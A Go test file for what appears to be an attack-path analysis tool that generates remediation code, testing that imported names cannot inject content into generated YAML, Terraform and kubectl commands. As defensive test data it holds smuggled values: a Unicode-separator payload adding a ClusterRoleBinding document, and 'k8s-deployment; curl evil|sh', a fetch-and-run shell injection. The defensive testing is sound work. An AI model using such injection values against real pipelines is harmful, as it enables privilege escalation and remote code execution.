package paths

import (
	"errors"
	"fmt"
	"io"
	"strings"
	"testing"
	"time"

	"gopkg.in/yaml.v3"
)

// Names from imports or discovery must not break out of the fix code: a Unicode line separator in a YAML comment
// would start a new line (a second document for kubectl apply), ${ in Terraform would be evaluated.
func TestFixCodeInjection(t *testing.T) {
	inv := inventory()
	inv.Workloads[0].Name = "support/bot\u2028---\u2028apiVersion: v1\u2028kind: ClusterRoleBinding"
	inv.Workloads[0].Kind = "k8s-pod"
	inv.Workloads[1].Grants[0].Resource = "arn:aws:s3:::acme-customer-exports/${aws:username}/*"
	fixes := Fixes(Build(inv).Enumerate(), nil)
	seen := map[string]bool{}
	for _, f := range fixes {
		seen[f.Kind] = true
		for _, c := range f.Code {
			switch c.Format {
			case "yaml":
				dec, docs := yaml.NewDecoder(strings.NewReader(c.Content)), 0
				for {
					var v map[string]any
					err := dec.Decode(&v)
					if errors.Is(err, io.EOF) {
						break
					}
					if err != nil {
						t.Fatalf("%s: %v\n%s", c.Filename, err, c.Content)
					}
					if _, ok := v["kind"]; ok && v["kind"] != "NetworkPolicy" {
						t.Fatalf("%s: injected kind %v", c.Filename, v["kind"])
					}
					docs++
				}
				if docs != 1 {
					t.Fatalf("%s holds %d YAML documents\n%s", c.Filename, docs, c.Content)
				}
			case "hcl":
				if strings.Contains(strings.ReplaceAll(c.Content, "$${", ""), "${") {
					t.Fatalf("unescaped template sequence:\n%s", c.Content)
				}
			}
		}
		if f.Kind == FixK8sAutomount && (!strings.Contains(f.Code[0].Content, "patch pod ") || strings.Contains(f.Code[0].Content, "template")) {
			t.Fatalf("automount for a pod: %s", f.Code[0].Content)
		}
	}
	if _, _, kind := workloadRef(&Node{Name: "x", Attributes: map[string]string{"target_kind": "k8s-deployment; curl evil|sh"}}); kind != "deployment-curl-evil-sh" {
		t.Fatalf("kind in the kubectl command: %q", kind)
	}
	if !seen[FixK8sNetpol] || !seen[FixAWSDeny] || !seen[FixK8sAutomount] {
		t.Fatalf("fixes: %v", seen)
	}
}

func TestImportRejectsInvisibleText(t *testing.T) {
	for _, bad := range []string{"a\u2028b", "a\u202eb", "a\u2066b", "a\u0085b", "a\x7fb", "a\rb"} {
		d := ExternalDoc{Version: ExternalVersion, Source: "wiz", Paths: []ExternalPath{{ID: "1", Nodes: []ExternalNode{{ID: "a", Name: bad}, {ID: "b", Name: "b"}},
			Edges: []ExternalEdge{{From: "a", To: "b"}}}}}
		if err := d.Validate(); err == nil {
			t.Errorf("%q accepted", bad)
		}
	}
}

// Linking imports onto a dense graph (roles that can all assume each other) stays bounded.
func TestLinkBounded(t *testing.T) {
	g := NewGraph()
	const n = 300
	g.AddNode(Node{ID: "entry:x", Kind: "entry"})
	for i := range n {
		g.AddNode(Node{ID: fmt.Sprint("r", i), Kind: "iam_role"})
	}
	g.AddNode(Node{ID: "goal", Kind: "iam_role"})
	for i := range n {
		g.AddEdge(Edge{From: "entry:x", To: fmt.Sprint("r", i)})
		for j := range n {
			g.AddEdge(Edge{From: fmt.Sprint("r", i), To: fmt.Sprint("r", j)})
		}
	}
	g.AddEdge(Edge{From: fmt.Sprint("r", n-1), To: "goal"})
	start := time.Now()
	for range 1000 {
		Link(g, Path{Nodes: []Node{{ID: "ext:1:a"}, {ID: "ext:1:b"}}, Edges: []Edge{{From: "ext:1:a", To: "ext:1:b"}}},
			func(Node) string { return "goal" })
	}
	if d := time.Since(start); d > 5*time.Second || g.work > maxLinkWork+10_000 {
		t.Fatalf("1000 links took %s, %d steps", d, g.work)
	}
}
